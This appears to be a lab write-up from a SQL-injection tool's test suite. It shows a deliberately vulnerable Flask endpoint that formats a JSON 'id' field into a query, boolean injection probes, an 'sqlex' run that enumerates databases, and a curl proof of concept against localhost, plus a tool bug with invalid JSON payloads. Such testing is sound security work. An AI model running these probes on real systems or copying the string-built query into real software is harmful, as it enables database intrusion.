# LAB-07 — Injection through a JSON body field

**Target** `POST http://127.0.0.1:8000/mysql/api/product`, body `{"id": 1}`
**Transcript** [`../transcripts/LAB-07-mysql-json-body.txt`](../transcripts/LAB-07-mysql-json-body.txt)

## The sink

```python
data = request.get_json(force=True, silent=True) or {}
q = "SELECT id,name,category,price FROM products WHERE id = %s" % data.get("id", 1)
```

The oracle is the JSON response body:

```
{"id": "1 AND 1=1"}  ->  {"status": "ok", "items": [...]}
{"id": "1 AND 1=2"}  ->  {"status": "empty", "items": []}
```

`silent=True` matters: a body that fails to parse does not error, it silently
becomes `{}` and the handler falls back to `id=1`. A malformed injection is
indistinguishable from a failed one.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/api/product" -d '{"id": 1}' -t B -b \
      --flush-session --threads 8 --current-db --dbs
```

## Result

```
[INFO] testing 'JSON' parameter 'id'
[SUCCESS] 'id' is vulnerable

[POC] curl -sS -k -i -X POST --data-raw '{"id": "1 AND 09566=9566"}' \
      'http://127.0.0.1:8000/mysql/api/product'

[INFO] current database: 'shop'
```

## Defects this lab exposed

The body is JSON, and the injected body has to stay JSON. sqlex was emitting:

```
{"id": 1) AND 01781=1781-- wXyW}
```

which is not valid JSON. Flask's parser rejected it, `silent=True` turned that
into `{}`, the handler used its default `id=1`, and every probe returned the same
page — so the parameter was reported as not injectable
([FIXES.md #8](../FIXES.md)).

The fix re-emits an unquoted scalar as a quoted string when a payload goes into
it, which is what the application concatenates anyway. The PoC above is valid
JSON and reproduces by hand.
